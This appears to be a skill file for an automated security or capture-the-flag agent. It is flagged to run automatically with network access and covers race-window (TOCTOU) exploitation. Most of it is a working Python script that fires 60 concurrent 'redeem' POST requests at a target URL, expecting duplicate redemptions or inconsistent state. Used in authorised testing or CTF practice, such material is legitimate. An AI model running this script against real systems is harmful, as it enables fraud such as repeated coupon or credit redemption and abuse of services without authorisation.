---
id: gap-pwn-race-window
name: Race window exploitation
description: Widen and hit TOCTOU/race windows with parallel requests.
category: pwn
triggers: [race, toctou, race window, concurrency]
tools: [python3]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview, challenge-metasploit-b4e916]
references: [skill:pwn-category-overview, skill:challenge-metasploit-b4e916]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Race window

## Steps

### 1. Send concurrent state-changing requests

```python
import concurrent.futures
import urllib.parse
import urllib.request

url = "{target}"
data = urllib.parse.urlencode({"action": "redeem", "code": "TEST"}).encode()
def hit(_):
    try:
        req = urllib.request.Request(url, data=data, method="POST")
        return urllib.request.urlopen(req, timeout=8).status
    except Exception as exc:
        return type(exc).__name__

with concurrent.futures.ThreadPoolExecutor(max_workers=30) as pool:
    print(list(pool.map(hit, range(60))))
```

## Expected

Multiple successful redemptions or inconsistent state from the race.
